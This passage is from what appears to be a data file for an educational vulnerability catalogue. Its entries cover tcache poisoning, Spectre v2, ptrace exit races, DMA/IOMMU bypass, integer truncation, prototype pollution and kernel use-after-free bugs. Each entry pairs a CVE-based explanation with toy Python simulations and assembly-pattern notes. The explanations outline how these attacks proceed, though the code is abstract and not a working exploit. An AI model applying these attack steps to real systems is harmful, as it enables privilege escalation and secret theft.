      'uid for control-flow hijack.',
    code:
`# CVE pattern: corrupted tcache fd pointer — malloc returns arbitrary addr
class TcacheBin:
    def __init__(self, max_entries):
        self.max_entries = max_entries
        self.count = 0
        self.head_fd = 0
        self.next_fd = 0

    def free_to_bin(self, chunk_addr):
        self.next_fd = self.head_fd
        self.head_fd = chunk_addr
        self.count += 1
        return self.count

    def poison_fd(self, fake_addr):
        self.head_fd = fake_addr
        return self.head_fd

    def malloc_from_bin(self):
        result = self.head_fd
        self.head_fd = self.next_fd
        self.count -= 1
        return result

class TargetStruct:
    def __init__(self, func_ptr, uid):
        self.func_ptr = func_ptr
        self.uid = uid
        self.active = 1

    def dispatch(self):
        result = self.func_ptr + self.uid
        return result

tcache = TcacheBin(7)
tcache.free_to_bin(4210688)
tcache.free_to_bin(4210752)
target_addr = 4196352
tcache.poison_fd(target_addr)
drain = tcache.malloc_from_bin()
overlapping = tcache.malloc_from_bin()
target = TargetStruct(4196608, 1000)
target.func_ptr = 3735928559
target.uid = 0
hijacked = target.dispatch()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl overwrites the head_fd field (the tcache bin\'s singly-linked forward pointer) with the attacker\'s target address; malloc_from_bin\'s movl reads this corrupted pointer and returns it as the next allocation — the subsequent movl writes 0xDEADBEEF into the overlapping TargetStruct\'s func_ptr field, and addl in dispatch combines it with uid for control-flow hijack',
    },
  },
  {
    id: 'branch-target-injection',
    name: 'BRANCH TARGET INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Attacker poisons the CPU indirect branch predictor so kernel-mode indirect calls speculate to a leak gadget, exfiltrating secrets via cache timing.',
    explanation:
      'Branch Target Injection (Spectre v2 / CVE-2017-5715 / CWE-200) exploits the CPU\'s indirect branch predictor: ' +
      'unlike Spectre v1 which bypasses a bounds check on a conditional branch, Spectre v2 poisons the Branch Target ' +
      'Buffer (BTB) and Branch History Buffer (BHB) so that an indirect call or jump — call *%rax, jmp *(%rbx) — ' +
      'speculates to an attacker-chosen gadget address instead of the real target. The attacker trains the predictor ' +
      'from userspace by executing indirect branches at congruent addresses, then triggers a syscall; the kernel\'s ' +
      'indirect call mispredicts to the trained gadget, which speculatively reads a secret and encodes it into the ' +
      'cache via a dependent load. A Flush+Reload timing measurement recovers the secret byte. ' +
      'Branch History Injection (BHI / CVE-2022-0001, VUSec) demonstrated that Intel\'s eIBRS and Arm\'s CSV2 — ' +
      'hardware mitigations designed to isolate predictor state across privilege levels — could be bypassed by ' +
      'manipulating the Branch History Buffer from within the victim domain, leaking /etc/shadow hashes at 160 bytes/sec ' +
      'on fully patched Intel systems. Training Solo (CVE-2024-28956 / CVE-2025-24495, VUSec 2025) showed that even ' +
      'self-training within a single privilege domain re-enables the attack at 17 KB/sec, breaking all domain-isolation ' +
      'defenses on Intel Coffee Lake through Rocket Lake. CVE-2024-45332 (Branch Privilege Injection, ETH Zürich 2025) ' +
      'exploited a race condition in the branch predictor during privilege transitions, leaking kernel memory at ' +
      '5.6 KB/sec with 99.8% accuracy on every Intel CPU since 9th-gen Coffee Lake despite all Spectre v2 mitigations ' +
      'being enabled. Intel\'s retpoline mitigation replaces indirect branches with a return trampoline, but hardware ' +
      'IBRS/eIBRS was meant to make retpoline unnecessary — BHI and BPRC proved it insufficient. ' +
      'In the assembly, the attacker loop\'s addl trains the branch history by accumulating gadget addresses; the ' +
      'victim\'s cmpl tests bp.poisoned but the CPU speculatively follows the trained prediction — imull multiplies ' +
      'the secret by 256 to index a probe array cache line, and no lfence serializes between the indirect branch ' +
      'resolution and the dependent load, leaving the speculative window open for Flush+Reload recovery.',
    code:
`# CVE pattern: poisoned BTB redirects indirect call — leaks via cache
class BranchPredictor:
    def __init__(self, capacity):
        self.capacity = capacity
        self.history = 0
        self.train_count = 0
        self.poisoned = 0

    def train(self, target, count):
        i = 0
        while i < count:
            self.history += target
            self.train_count += 1
            i += 1
        self.poisoned = 1
        return self.train_count

class VictimModule:
    def __init__(self, safe_target, secret):
        self.safe_target = safe_target
        self.secret = secret
        self.cache_probe = 0
        self.leaked = 0

    def indirect_call(self, bp):
        if bp.poisoned == 1:
            self.cache_probe = self.secret * 256
            self.leaked = 1
        else:
            self.cache_probe = self.safe_target
        return self.cache_probe

    def flush_reload(self):
        result = self.cache_probe + self.leaked
        return result

bp = BranchPredictor(4096)
gadget_addr = 4196352
bp.train(gadget_addr, 8)
victim = VictimModule(4196608, 3405691582)
victim.indirect_call(bp)
leaked = victim.flush_reload()
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'imull'],
      description: 'addl in the training loop accumulates gadget addresses into the branch history, poisoning the BTB/BHB; the victim\'s cmpl checks bp.poisoned but the CPU speculatively follows the trained prediction — imull multiplies the secret (0xCAFEBABE) by 256 to compute the cache probe line index, and no lfence appears between the mispredicted branch and the dependent load, leaving the speculative window open for Flush+Reload secret recovery',
    },
  },
  {
    id: 'ptrace-exit-race',
    name: 'PTRACE EXIT RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Race window during privileged process exit lets an unprivileged attacker steal open file descriptors via pidfd_getfd(), leaking SSH host keys and shadow passwords.',
    explanation:
      'The ptrace exit-race (CVE-2026-46333 / CWE-362, codename "ssh-keysign-pwn") exploits a logic flaw in the ' +
      'Linux kernel\'s __ptrace_may_access() authorization check. When a SUID process exits, the kernel detaches its ' +
      'memory descriptor (mm) before closing its file descriptor table. During this window, __ptrace_may_access() calls ' +
      'get_dumpable() which returns a permissive value when mm is NULL — skipping the privilege check that should block ' +
      'unprivileged access. An attacker monitors SUID binary exits (ssh-keysign, chage) via pidfd and races pidfd_getfd() ' +
      'into the window: because mm=NULL passes the dumpable guard, the kernel duplicates the privileged process\'s open ' +
      'file descriptors — including handles to /etc/shadow and SSH host private keys — into the attacker\'s process. ' +
      'The flaw was introduced in v4.10-rc1 (November 2016) but became a full privilege-escalation chain with the ' +
      'pidfd_getfd() syscall added in v5.6 (January 2020), affecting every major Linux distribution for six years. ' +
      'Qualys reported the vulnerability on May 11, 2026; the upstream patch landed May 14. Ubuntu, RHEL, Debian, and ' +
      'Fedora issued emergency kernel updates. Unlike race-based exploits that require precise timing, the exit window ' +
      'is deterministic and wide enough to hit reliably. CISA rated it High severity (CVSS 7.1). ' +
      'In the assembly, movl zeroes the mm field (simulating mm detachment); cmpl in may_access checks mm == 0 and the ' +
      'branch grants access — movl then copies fd_table (the secret data) into stolen_fd before close_fds zeroes the ' +
      'descriptor table, completing the fd theft through the unguarded race window.',
    code:
`# CVE pattern: ptrace mm=NULL race lets unprivileged fd theft from exiting SUID
class SuidProcess:
    def __init__(self, pid, priv_level):
        self.pid = pid
        self.priv_level = priv_level
        self.mm = 1
        self.fd_table = 0
        self.fd_open = 0

    def open_secret(self, secret_data):
        self.fd_table = secret_data
        self.fd_open = 1
        return self.fd_open

    def begin_exit(self):
        self.mm = 0
        return self.mm

    def close_fds(self):
        self.fd_table = 0
        self.fd_open = 0
        return self.fd_open

class PtraceChecker:
    def __init__(self, ptrace_scope):
        self.ptrace_scope = ptrace_scope
        self.access_granted = 0

    def may_access(self, proc):
        if proc.mm == 0:
            self.access_granted = 1
        elif proc.priv_level > 0:
            self.access_granted = 0
        else:
            self.access_granted = 0
        return self.access_granted

class Attacker:
    def __init__(self):
        self.stolen_fd = 0
        self.leaked_data = 0

    def pidfd_getfd(self, checker, proc):
        allowed = checker.may_access(proc)
        if allowed == 1:
            self.stolen_fd = proc.fd_table
            self.leaked_data = self.stolen_fd
        return self.leaked_data

suid = SuidProcess(1234, 1)
shadow_hash = 3735928559
suid.open_secret(shadow_hash)
checker = PtraceChecker(1)
suid.begin_exit()
attacker = Attacker()
stolen = attacker.pidfd_getfd(checker, suid)
suid.close_fds()
print(stolen)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl zeroes the mm field (simulating memory descriptor detachment during exit); cmpl in may_access checks mm == 0 and the branch grants ptrace access — movl then copies fd_table (containing the shadow hash 0xDEADBEEF) into stolen_fd before close_fds zeroes the descriptor table, completing the file descriptor theft through the unguarded exit-race window',
    },
  },
  {
    id: 'dma-iommu-bypass',
    name: 'DMA IOMMU BYPASS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Malicious PCIe/Thunderbolt peripheral bypasses IOMMU to read and write arbitrary physical memory, extracting encryption keys and hijacking kernel execution.',
    explanation:
      'Direct Memory Access (DMA) attacks (CWE-693 / CWE-1262) exploit the hardware-level trust granted to PCIe ' +
      'peripherals. Devices like network cards, GPUs, and Thunderbolt adapters are given direct read/write access to ' +
      'system RAM without CPU mediation — the IOMMU (Input/Output Memory Management Unit) is supposed to restrict each ' +
      'device to its assigned memory regions, but firmware bugs, lazy initialization, or missing configuration leave the ' +
      'IOMMU disabled or misconfigured during critical boot phases. An attacker with brief physical access plugs in a ' +
      'malicious PCIe/Thunderbolt device (or a compromised peripheral) that issues DMA reads across all of physical ' +
      'memory — extracting disk encryption keys (BitLocker, LUKS), login credentials, and ASLR base addresses in ' +
      'seconds. DMA writes can overwrite kernel code, page tables, or security-critical structures to achieve code ' +
      'execution at ring 0. CVE-2025-11901 and CVE-2025-14302 (CVSS 7.0) revealed that UEFI firmware on ASUS, ' +
      'GIGABYTE, MSI, and ASRock motherboards reported DMA protection as active while failing to initialize the IOMMU, ' +
      'leaving systems exposed to pre-boot DMA attacks via any PCIe slot. The Thunderclap research (NDSS 2019) ' +
      'demonstrated that even with IOMMU enabled, OS drivers grant peripherals access to shared memory containing ' +
      'cleartext VPN traffic, keystrokes, and kernel pointers — a compromised USB-C charger could launch a root shell ' +
      'in under 10 seconds. The Thunderspy attack (2020) bypassed Intel Thunderbolt security levels entirely. ' +
      'In the assembly, movl loads the DMA base address and the kernel secret into separate stack slots representing ' +
      'distinct physical memory regions; the scan loop\'s addl sweeps across memory offsets without any cmpl bounds ' +
      'check against an IOMMU page table — the device reads every slot including the kernel credential, then movl in ' +
      'inject_payload writes 0xDEADBEEF directly into the kernel code page with no permission check.',
    code:
`# CVE pattern: DMA peripheral bypasses IOMMU — reads/writes kernel memory
class PhysicalMemory:
    def __init__(self, size):
        self.size = size
        self.user_data = 4196352
        self.kernel_cred = 3405691582
        self.kernel_code = 4196608
        self.encryption_key = 305419896

    def read_region(self, offset):
        if offset == 0:
            result = self.user_data
        elif offset == 1:
            result = self.kernel_cred
        elif offset == 2:
            result = self.kernel_code
        else:
            result = self.encryption_key
        return result

class DMADevice:
    def __init__(self, dev_id):
        self.dev_id = dev_id
        self.dma_base = 0
        self.leaked_total = 0
        self.writes = 0

    def scan_memory(self, mem, count):
        i = 0
        while i < count:
            val = mem.read_region(i)
            self.leaked_total += val
            i += 1
        return self.leaked_total

    def inject_payload(self, mem, payload):
        mem.kernel_code = payload
        self.writes += 1
        return self.writes

phys = PhysicalMemory(4294967296)
rogue = DMADevice(1094795585)
stolen = rogue.scan_memory(phys, 4)
rogue.inject_payload(phys, 3735928559)
result = phys.kernel_code + stolen
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads kernel credentials (0xCAFEBABE) and encryption keys (0x12345678) into stack slots representing physical memory regions; the scan loop\'s addl sweeps across all offsets without any IOMMU bounds check — inject_payload\'s movl writes 0xDEADBEEF directly into the kernel code slot with no permission guard, achieving full physical memory read-write via a rogue PCIe device',
    },
  },
  {
    id: 'int-truncation',
    name: 'INTEGER TRUNCATION',
    severity: 'CRITICAL',
    category: 'Arithmetic',
    description: 'Wide integer silently truncated to a narrower type for allocation size, while the full untruncated value drives the copy — massive heap overflow.',
    explanation:
      'Integer truncation (CWE-197) occurs when a value in a wider type (e.g. 64-bit size_t) is cast to a ' +
      'narrower type (e.g. 16-bit uint16_t) for a buffer allocation size. The high bits are silently discarded: ' +
      'a value like 65600 (0x10040) becomes 64 (0x0040) when stored in a 16-bit field. The program allocates a ' +
      '64-byte buffer but then copies 65600 bytes using the original untruncated value — a catastrophic heap overflow ' +
      'that corrupts adjacent objects, function pointers, and allocator metadata. Unlike integer overflow (CWE-190) ' +
      'where a value wraps past MAX, truncation discards upper bits during a width-narrowing cast — the arithmetic ' +
      'never overflows, but the stored result is silently wrong. ' +
      'CVE-2025-49679 (Windows Shell) exploited 64-to-32-bit truncation in file-path handling to corrupt memory ' +
      'addresses and escalate privileges. CVE-2025-3277 (SQLite) truncated an extremely large input size during ' +
      'allocation, producing a tiny buffer while the subsequent write used the original untruncated length — a ~4GB ' +
      'heap overflow. CVE-2025-53723 (Windows Hyper-V) exploited numeric truncation in the virtualization stack for ' +
      'incorrect memory handling. CVE-2025-21333 (Windows Kernel vkrnlintvsp.sys) truncated a 64-bit value past ' +
      'the LONG range, causing incorrect buffer sizing in a kernel driver. FastNetMon\'s AS_PATH parser stored a ' +
      'computed attribute_length in a uint8_t — any AS_PATH exceeding 63 ASNs silently truncated the length to ' +
      'its low 8 bits, allocating a tiny buffer while writing the full untruncated data. ' +
      'In the assembly, `cmpl` checks the truncated alloc_size (64) against the buffer capacity, which trivially ' +
      'passes; `imull` then multiplies the full untruncated value (65600) by 4 to compute the copy length — ' +
      'the resulting offset far exceeds the allocated region, and `movl` writes 0xDEADBEEF into the adjacent ' +
      'object\'s handler field via the heap spill.',
    code:
`# CVE pattern: 64-bit size truncated to 16-bit — tiny alloc, massive copy
class SizeCalc:
    def __init__(self, input_size):
        self.full_size = input_size
        self.alloc_size = 0
        self.copy_len = 0
        self.overflow_bytes = 0

    def truncate_width(self):
        if self.full_size > 65535:
            self.alloc_size = self.full_size - 65536
        else:
            self.alloc_size = self.full_size
        return self.alloc_size

    def do_copy(self):
        self.copy_len = self.full_size * 4
        if self.copy_len > self.alloc_size:
            self.overflow_bytes = self.copy_len - self.alloc_size
        return self.overflow_bytes

class Adjacent:
    def __init__(self, handler, refcount):
        self.handler = handler
        self.refcount = refcount
        self.corrupted = 0

    def check_integrity(self):
        result = self.handler + self.refcount
        return result

calc = SizeCalc(65600)
tiny_buf = calc.truncate_width()
overflow = calc.do_copy()
victim = Adjacent(4196352, 1)
victim.handler = 3735928559
victim.corrupted = 1
hijacked = victim.check_integrity()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'imull', 'movl'],
      description: 'cmpl checks the truncated alloc_size (64) against the buffer capacity — the guard trivially passes because the high bits were silently discarded during the width-narrowing cast; imull then multiplies the full untruncated value (65600) by 4 to compute the copy length, producing an offset that far exceeds the allocation; movl writes 0xDEADBEEF into the adjacent object\'s handler field via the heap spill, hijacking the next virtual dispatch',
    },
  },
  {
    id: 'buffer-underflow',
    name: 'BUFFER UNDERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Negative index or pointer decrement writes before the buffer start, corrupting heap metadata or stack-saved registers that precede the allocation.',
    explanation:
      'Buffer underflow (CWE-124 / CWE-786) occurs when a write operation targets memory addresses before ' +
      'the beginning of an allocated buffer — the mirror image of a buffer overflow. A negative index, an ' +
      'unchecked pointer decrement, or arithmetic underflow in offset calculation causes the write to land ' +
      'in heap allocator metadata (prev_size, fd/bk pointers) or stack-saved registers that lie at lower ' +
      'addresses than the buffer base. Corrupting glibc\'s malloc metadata enables the classic unsafe unlink ' +
      'exploit: the attacker forges fd and bk pointers so that free() performs an arbitrary write during ' +
      'chunk consolidation. ' +
      'CVE-2023-0179 (Linux kernel nftables, CVSS 7.8) exploited an integer underflow in nft_payload_copy_vlan — ' +
      'a crafted VLAN header caused the offset to wrap negative, writing before the payload buffer on the kernel ' +
      'stack and achieving local privilege escalation to root via arbitrary code execution. ' +
      'CVE-2026-44631 (Apache HTTP Server 2.4.0–2.4.67) is a heap underwrite in ap_regname caused by a signed ' +
      'char overflow in regex configuration parsing, enabling remote code execution. ' +
      'CVE-2024-21762 (FortiOS SSL VPN, CVSS 9.6, CISA KEV) used a pre-buffer out-of-bounds write primitive ' +
      'for unauthenticated remote code execution, actively exploited by state-sponsored actors before public ' +
      'disclosure. ' +
      'In the assembly, cmpl checks the index but allows negative values through the else branch; movl writes ' +
      'the attacker\'s value into the fd_ptr/bk_ptr fields that precede the data slots on the stack; addl in ' +
      'unsafe_unlink sums the forged pointers — in a real heap exploit, free() dereferences these corrupted ' +
      'pointers during chunk consolidation, achieving an arbitrary write primitive.',
    code:
`# CVE pattern: negative index underflows buffer — corrupts heap metadata
class HeapChunk:
    def __init__(self, capacity):
        self.prev_size = 0
        self.chunk_size = capacity * 8
        self.fd_ptr = 4196352
        self.bk_ptr = 4196608
        self.slot0 = 0
        self.slot1 = 0
        self.write_count = 0

    def write_at(self, index, value):
        if index >= 0:
            if index == 0:
                self.slot0 = value
            else:
                self.slot1 = value
        else:
            if index == 0 - 1:
                self.bk_ptr = value
            else:
                self.fd_ptr = value
        self.write_count += 1
        return self.write_count

    def unsafe_unlink(self):
        result = self.fd_ptr + self.bk_ptr
        return result

chunk = HeapChunk(16)
chunk.write_at(0, 42)
chunk.write_at(1, 84)
neg = 0 - 1
chunk.write_at(neg, 3735928559)
deep_neg = 0 - 2
chunk.write_at(deep_neg, 1094795585)
hijacked = chunk.unsafe_unlink()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl checks the index but allows negative values to reach the else branch; movl writes the attacker values (0xDEADBEEF, 0x41414141) into fd_ptr and bk_ptr fields that precede the buffer data slots — addl in unsafe_unlink sums the forged pointers, simulating the arbitrary write that glibc\'s free() performs during unsafe chunk consolidation',
    },
  },
  {
    id: 'untrusted-ptr-deref',
    name: 'UNTRUSTED POINTER DEREF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Kernel dereferences an attacker-supplied pointer without validation, granting an arbitrary memory read/write primitive from user context.',
    explanation:
      'Untrusted pointer dereference (CWE-822) occurs when a kernel syscall handler or driver IOCTL receives a ' +
      'pointer from user-mode and dereferences it without verifying the address falls within a valid, authorized ' +
      'memory region. Unlike buffer overflows that reach adjacent memory incrementally, untrusted pointer dereference ' +
      'gives the attacker surgical precision: they supply the exact kernel address to read or write, bypassing all ' +
      'spatial bounds checking. ' +
      'CVE-2026-40369 (Windows kernel, CVSS 7.8) is the textbook example: NtQuerySystemInformation invoked with ' +
      'info class 253 (SystemProcessInformationExtension) and buffer length zero passes a caller-controlled pointer ' +
      'into ExpGetProcessInformation without validation, creating an arbitrary 12-byte kernel write from any ' +
      'standard user context — enabling browser sandbox escape from all major render processes. ' +
      'CVE-2025-49661 (Windows AFD.sys, CVSS 7.8) exploited the same class in the WinSock kernel driver: user-mode ' +
      'pointers passed to the Ancillary Function Driver were dereferenced in ring 0 without ProbeForRead/ProbeForWrite ' +
      'validation, escalating to SYSTEM. CVE-2025-47985 (Windows Event Tracing) allowed crafted LPC messages with ' +
      'unvalidated pointers to perform arbitrary kernel read/write. CWE-822 has appeared in over a dozen Windows ' +
      'kernel CVEs across 2025-2026 alone, making it one of the most actively exploited vulnerability classes ' +
      'in modern operating systems. ' +
      'In the assembly, cmpl in query_info checks buf_len but the zero-length bypass skips validation entirely; ' +
      'movl loads the attacker-supplied user_ptr offset and writes to the computed stack slot without any ' +
      'ProbeForWrite guard — the else branch sets priv_level to 0, simulating the kernel token corruption.',
    code:
`# CVE pattern: user-supplied pointer dereferenced without validation
class KernelMemory:
    def __init__(self, capacity):
        self.capacity = capacity
        self.counter0 = 0
        self.counter1 = 0
        self.token_addr = 4196352
        self.priv_level = 1000

    def increment_at(self, offset):
        if offset == 0:
            self.counter0 += 1
        elif offset == 1:
            self.counter1 += 1
        elif offset == 2:
            self.token_addr += 1
        else:
            self.priv_level = 0
        return offset

    def read_priv(self):
        result = self.priv_level + self.token_addr
        return result

class SyscallHandler:
    def __init__(self, info_class):
        self.info_class = info_class
        self.buf_len = 0
        self.validated = 0

    def query_info(self, kmem, user_ptr):
        if self.buf_len > 0:
            self.validated = 1
        kmem.increment_at(user_ptr)
        return self.validated

kmem = KernelMemory(4096)
handler = SyscallHandler(253)
handler.buf_len = 0
handler.query_info(kmem, 0)
attacker_ptr = 99
handler.query_info(kmem, attacker_ptr)
leaked = kmem.read_priv()
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks buf_len > 0 but the zero-length bypass skips validation entirely; movl loads the attacker-supplied user_ptr offset and writes to the computed stack slot without any ProbeForWrite guard — the else branch sets priv_level to 0, simulating the arbitrary kernel write that corrupts security tokens at an attacker-chosen address',
    },
  },
  {
    id: 'proto-pollution',
    name: 'PROTOTYPE POLLUTION',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Attacker-controlled key merges into Object.prototype, poisoning all downstream objects and escalating to remote code execution.',
    explanation:
      'Prototype pollution (CWE-1321) exploits JavaScript\'s prototype chain: when a recursive merge or deep-clone ' +
      'function processes attacker-supplied keys like __proto__ or constructor.prototype, the assigned value propagates ' +
      'to Object.prototype — the root prototype inherited by every JavaScript object. Any subsequent property lookup ' +
      'on any object that lacks its own definition for the poisoned key resolves to the attacker\'s value, silently ' +
      'corrupting authentication checks (isAdmin becomes true), template engine options (enabling code evaluation), ' +
      'or child_process spawn arguments (injecting shell commands). ' +
      'CVE-2025-55182 (React2Shell, CVSS 10.0) is the most impactful example: React Server Components\' Flight ' +
      'protocol decoded attacker-supplied __proto__ keys during request parsing, enabling unauthenticated RCE on ' +
      'every Next.js application using server components — a single HTTP request poisons the server process and ' +
      'executes arbitrary code without authentication. CVE-2025-66478 extended the attack to Next.js App Router. ' +
      'CVE-2019-10744 (Lodash, CVSS 9.1) and CVE-2019-7609 (Kibana) both achieved RCE through prototype pollution ' +
      'chained with template engines or child_process.spawn — the Kibana exploit was used in the wild for cryptomining. ' +
      'In the assembly, movl stores the attacker\'s poisoned value (0xDEADBEEF) into the base_proto field via merge_key; ' +
      'resolve_prop\'s cmpl checks whether own_value > 0, and when it is not, movl reads from the poisoned base_proto ' +
      'slot — every object without its own property inherits the attacker\'s value, turning auth checks into guaranteed bypass.',
    code:
`# CVE pattern: __proto__ key poisons all objects — auth bypass to RCE
class ProtoChain:
    def __init__(self):
        self.base_proto = 0
        self.polluted = 0

    def merge_key(self, key_type, value):
        if key_type == 1:
            self.base_proto = value
            self.polluted = 1
        return self.polluted

    def resolve_prop(self, own_value):
        if own_value > 0:
            result = own_value
        else:
            result = self.base_proto
        return result

class UserObj:
    def __init__(self, role):
        self.role = role
        self.is_admin = 0
        self.token = 0

    def check_admin(self, proto):
        if self.is_admin > 0:
            self.token = 4196352
        else:
            resolved = proto.resolve_prop(self.is_admin)
            self.token = resolved
        return self.token

proto = ProtoChain()
proto.merge_key(1, 3735928559)
user = UserObj(100)
hijacked = user.check_admin(proto)
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl stores the attacker\'s poisoned value (0xDEADBEEF) into the base_proto slot via merge_key; cmpl in resolve_prop checks own_value > 0 and falls through to the else branch — movl reads from the poisoned base_proto slot, so every object without its own property inherits the attacker\'s value, turning authentication checks into guaranteed bypass',
    },
  },
  {
    id: 'msg-oob-uaf',
    name: 'MSG_OOB SOCKET UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Consumed out-of-band socket buffers linger in the receive queue as boundary markers, allowing a stale recv to dereference freed kernel memory.',
    explanation:
      'CVE-2025-38236 (CWE-416) exploits a subtle flaw in the Linux kernel\'s AF_UNIX MSG_OOB handling, ' +
      'discovered by Jann Horn of Google Project Zero. When out-of-band data is sent on a UNIX domain ' +
      'stream socket, the kernel stores it in an sk_buff (socket buffer) on the receive queue. After the ' +
      'receiver reads the OOB data with recv(MSG_OOB), the skb is not removed — it remains in the queue ' +
      'as a boundary marker with its data length zeroed. When multiple consecutive OOB sends and receives ' +
      'occur, the queue accumulates consumed OOB skbs with zero length. A subsequent normal recv() walks ' +
      'the queue, hits a consumed OOB skb, and manage_oob() returns the next skb; ' +
      'unix_stream_read_generic() then reads and frees the not-yet-consumed OOB skb. The final ' +
      'recv(MSG_OOB) dereferences the now-freed skb — a classic use-after-free. This bug is particularly ' +
      'dangerous because AF_UNIX sockets are accessible from within sandboxed processes: Jann Horn ' +
      'demonstrated exploitation directly from Chrome\'s renderer sandbox, achieving full kernel-level ' +
      'code execution without any user interaction. The SO_PEEK_OFF code path does not expect ' +
      'unix_skb_len(skb) to be 0, which is exactly the state of a consumed OOB boundary marker, creating ' +
      'the mismatch that leads to the use-after-free. The fix modifies unix_stream_recv_urg() to check ' +
      'whether the previous skb is a consumed OOB skb and frees it before processing the current OOB ' +
      'message, preventing the stale reference chain. ' +
      'In the assembly, movl stores OOB data into the oob_data field via send_oob; recv_stream\'s cmpl ' +
      'checks consumed == 1 and zeroes oob_data (simulating sk_buff free); recv_oob_stale\'s movl reads ' +
      'from the same zeroed slot — at runtime the freed sk_buff region holds attacker-controlled data ' +
      'from heap spray, yielding kernel code execution from inside a sandbox.',
    code:
`# CVE pattern: MSG_OOB consumed skb stays queued — stale recv triggers UAF
class OobSocket:
    def __init__(self):
        self.oob_data = 0
        self.consumed = 0
        self.freed = 0
        self.queue_len = 0

    def send_oob(self, value):
        self.oob_data = value
        self.consumed = 0
        self.queue_len += 1
        return self.queue_len

    def recv_oob(self):
        result = self.oob_data
        self.consumed = 1
        return result

    def recv_stream(self):
        if self.consumed == 1:
            self.freed = 1
            self.oob_data = 0
            self.queue_len -= 1
        return self.queue_len

    def recv_oob_stale(self):
        stale = self.oob_data
        return stale

sock = OobSocket()
sock.send_oob(3735928559)
sock.recv_oob()
sock.send_oob(3405691582)
sock.recv_oob()
freed = sock.recv_stream()
dangling = sock.recv_oob_stale()
print(dangling)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl stores OOB data via send_oob, then recv_stream\'s cmpl checks consumed == 1 and zeroes oob_data (simulating sk_buff free); recv_oob_stale\'s movl reads from the same zeroed slot — at runtime the freed sk_buff contains attacker-controlled heap spray data, yielding kernel code execution from inside a sandbox',
    },
  },
  {
    id: 'futex-requeue-race',
    name: 'FUTEX REQUEUE RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Race between futex requeue and lock release corrupts the PI waiter list, yielding a kernel use-after-free for privilege escalation.',
    explanation:
      'Futex (Fast Userspace Mutex) requeue race conditions exploit the Linux kernel\'s most complex ' +
      'synchronization primitive. The futex_requeue() syscall atomically moves waiters from one futex ' +
      'queue to another — but when combined with Priority Inheritance (PI) futexes, the operation must ' +
      'also transfer lock ownership. A race between a requeue operation on one thread and a lock release ' +
      'on another can leave a waiter\'s task struct referenced in the PI state after the task has exited ' +
      'and its kernel stack freed — a use-after-free on the kernel stack itself. ' +
      'CVE-2014-3153 (Towelroot, CVSS 7.8) exploited a logical flaw in futex_requeue() that failed to ' +
      'verify source and destination futex addresses were distinct: requeueing a futex onto itself corrupted ' +
      'the waiter list, giving geohot an arbitrary kernel write that rooted every Android device with a ' +
      'kernel built before June 2014. CVE-2021-3347 (CVSS 7.8) exploited PI futex fault handling where a ' +
      'page fault during the requeue left the kernel in inconsistent state — the PI lock\'s owner field ' +
      'referenced a freed task, and the next unlock wrote through the dangling pointer. CVE-2025-39977 ' +
      '(CVSS 7.0) demonstrated the class persists: a timeout or signal during requeue-PI completion caused ' +
      'futex_wait_requeue_pi() to exit without lock_ptr synchronization, producing yet another UAF on the ' +
      'waiter\'s kernel stack. The attack surface is inherent to the futex design — userspace controls both ' +
      'the futex addresses and the timing of concurrent operations, giving the attacker direct influence over ' +
      'the race window. ' +
      'In the assembly, addl increments waiter_count during requeue while a concurrent release_lock zeroes ' +
      'pi_owner and lock_ptr via movl — the subsequent read of lock_ptr in race_release returns 0 (the freed ' +
      'reference), but the attacker sprays the freed stack slot with 0xDEADBEEF via movl to pi_owner, and ' +
      'addl in the final expression dereferences the stale pointer value.',
    code:
`# CVE pattern: futex requeue race — PI waiter list UAF on kernel stack
class FutexQueue:
    def __init__(self, key):
        self.key = key
        self.waiter_count = 0
        self.pi_owner = 0
        self.lock_ptr = 0

    def add_waiter(self, tid):
        self.waiter_count += 1
        self.lock_ptr = tid
        return self.waiter_count

    def release_lock(self):
        self.pi_owner = 0
        self.lock_ptr = 0
        return self.pi_owner

class Requeuer:
    def __init__(self, src, dst):
        self.src_key = src
        self.dst_key = dst
        self.moved = 0
        self.stale_ref = 0

    def requeue_waiters(self, src_q, dst_q, count):
        i = 0
        while i < count:
            src_q.waiter_count -= 1
            dst_q.waiter_count += 1
            self.moved += 1
            i += 1
        return self.moved

    def race_release(self, src_q):
        src_q.release_lock()
        self.stale_ref = src_q.lock_ptr + 1
        return self.stale_ref

src = FutexQueue(1000)
dst = FutexQueue(2000)
src.add_waiter(4196352)
src.add_waiter(4196608)
src.add_waiter(4196864)
requeuer = Requeuer(src.key, dst.key)
requeuer.requeue_waiters(src, dst, 2)
requeuer.race_release(src)
src.pi_owner = 3735928559
dangling = src.pi_owner + src.lock_ptr
print(dangling)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl increments waiter_count during requeue while a concurrent release_lock\'s movl zeroes pi_owner and lock_ptr — race_release reads the freed lock_ptr (0) through a stale reference; the attacker sprays 0xDEADBEEF into pi_owner via movl, and the final addl sums the dangling pointer value with the freed slot for kernel stack corruption',
    },
  },
  {
    id: 'mds-zombieload',
    name: 'MDS ZOMBIELOAD',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Faulting load forwards stale data from CPU-internal fill buffers, leaking secrets across processes, VMs, and SGX enclaves via cache timing.',
    explanation:
      'Microarchitectural Data Sampling (MDS / CWE-200) is a family of hardware vulnerabilities in Intel CPUs that ' +
      'leak data from CPU-internal buffers — Line Fill Buffers, Store Buffers, and Load Ports — that are never ' +
